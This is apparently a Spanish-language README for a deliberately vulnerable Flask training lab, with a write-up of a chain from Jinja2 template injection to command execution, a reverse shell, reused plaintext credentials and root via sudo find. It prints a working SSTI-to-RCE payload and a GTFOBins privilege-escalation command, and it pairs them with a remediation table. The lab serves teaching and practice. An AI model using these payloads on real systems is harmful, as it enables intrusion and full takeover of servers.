# FlowDesk

![CI](https://github.com/yeray-tudela/flowdesk-lab/actions/workflows/docker-build.yml/badge.svg)
![Stack](https://img.shields.io/badge/stack-Flask%20%C2%B7%20nginx%20%C2%B7%20Docker-0e7c86)
![Nivel](https://img.shields.io/badge/cadena-SSTI%20%E2%86%92%20RCE%20%E2%86%92%20root-8a2231)

Laboratorio web deliberadamente vulnerable, montado para practicar y documentar una cadena
de explotación completa y resolverlo como caja negra desde una Kali Linux:

```
Reconocimiento → SSTI → RCE → Reverse shell → Credenciales → Movimiento lateral → Root
```

FlowDesk es un gestor de tareas de equipo escrito en Flask. La aplicación es original,
inspirada en el género de herramientas tipo Asana o Linear; no reproduce ninguna marca real.

> Entorno aislado y con fines formativos. No lo expongas a Internet ni lo uses contra sistemas
> de terceros. Todas las credenciales que aparecen son ficticias.

Autor: **Yeray Tudela** · *Y3R4T* · [github.com/yeray-tudela](https://github.com/yeray-tudela)

---

## Arranque

```bash
git clone https://github.com/yeray-tudela/flowdesk-lab.git
cd flowdesk-lab
docker compose up -d --build
```

Un contenedor con `supervisor` levanta nginx + gunicorn + sshd y simula el servidor
`flowdesk-web-01`. La web corre como el usuario de servicio `flowdesk_svc`, sin privilegios;
la escalada a root se consigue dentro del propio laboratorio.

Servicios publicados (ver `docker-compose.yml`): `8080` web, `8443` https, `2222` ssh.
Para pararlo: `docker compose down`.

---

## Write-up

### 1. Reconocimiento
`nmap -sC -sV -p- <IP>` descubre los puertos **2222** (ssh), **8080** y **8443** (nginx).
El `robots.txt` deja pistas de rutas internas: `/profile`, `/card` y `/api/`.

### 2. Punto de inyección
La sección de tareas escapa el HTML, pero el **Perfil → Share Card** (`/card`) renderiza los
campos del perfil tal cual. Ahí está el vector.

### 3. SSTI
El payload `{{7*7}}` devuelve `49`: el servidor evalúa plantillas **Jinja2** (Flask / Python).

![SSTI = 49](docs/img/01-ssti-49.png)

### 4. De SSTI a ejecución de comandos (RCE)

```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
```

Respuesta: `uid=1000(flowdesk_svc)`. Ejecución de comandos como usuario de servicio.

![RCE como flowdesk_svc](docs/img/02-rce-flowdesk_svc.png)

### 5. Reverse shell
Con un listener en Kali (`nc -lvnp 4444`) y un payload que llama a `/dev/tcp`, la ejecución
puntual se convierte en una shell interactiva como `flowdesk_svc`.

### 6. Credenciales expuestas
Enumerando el sistema aparece `/opt/flowdesk/shared/notifier.env`, con la contraseña del
usuario `m.keller` guardada en texto plano.

![Credenciales en notifier.env](docs/img/03-credenciales.png)

### 7. Movimiento lateral a m.keller
Esa contraseña también es válida por SSH (reutilización de credenciales). Ya como `m.keller`,
`sudo -l` muestra el camino: puede ejecutar `find` como root sin contraseña.

```
User m.keller may run the following commands on flowdesk-web-01:
    (root) NOPASSWD: /usr/bin/find
```

![sudo -l de m.keller](docs/img/05-mkeller-sudo.png)

### 8. Escalada a root
`find` admite ejecutar comandos con `-exec`; al lanzarlo con `sudo`, la shell hija hereda
privilegios de root ([GTFOBins](https://gtfobins.github.io/gtfobins/find/)):

```bash
sudo find . -exec /bin/bash \; -quit
```

Sin `sudo`, `find` corre como `m.keller` y no eleva. Con `sudo`, el prompt pasa de `$` a `#`
y `whoami` devuelve `root`.

![Acceso root](docs/img/04-root.png)

---

## Remediación

| Punto débil | Mitigación |
|-------------|-----------|
| SSTI | No construir plantillas con entrada de usuario ni usar `render_template_string()` sobre datos controlables. |
| Secretos en claro | Gestor de secretos; fuera de rutas compartidas y del control de versiones. |
| Reutilización de contraseñas | Una contraseña por servicio (el correo no comparte clave con la cuenta de sistema). |
| `sudo` demasiado amplio | `NOPASSWD` sobre binarios como `find` equivale a dar root. Restringir en `sudoers`. |
| Privilegio mínimo | Correcto aquí: la web ya corría como `flowdesk_svc`, lo que acota el impacto del RCE. |

Herramientas: `nmap`, Burp Suite, `netcat`, SSH, GTFOBins.

---

## Estructura

| Ruta | Contenido |
|------|-----------|
| `app/`, `nginx/`, `Dockerfile`, `supervisord.conf` | La aplicación y el contenedor. |
| `docs/img/` | Capturas del write-up y carrusel de la publicación. |
| `.github/workflows/` | CI/CD: construye y publica la imagen Docker en cada push. |
| [`DEVOPS.md`](DEVOPS.md) | Cómo se contenedoriza y publica el laboratorio (Docker, Git, pipeline, registro). |
| `BRIEFING.md`, `KALI-SETUP.md`, `PISTAS.md` | El encargo, el montaje de Kali y pistas escalonadas. |
| `_solucion_/WALKTHROUGH.md` | Solución paso a paso. |

Si prefieres intentarlo a ciegas, no abras el write-up de arriba ni la carpeta `_solucion_`:
ataca el laboratorio solo desde fuera.

*Laboratorio y write-up por Yeray Tudela (Y3R4T). Entorno controlado, uso formativo.*
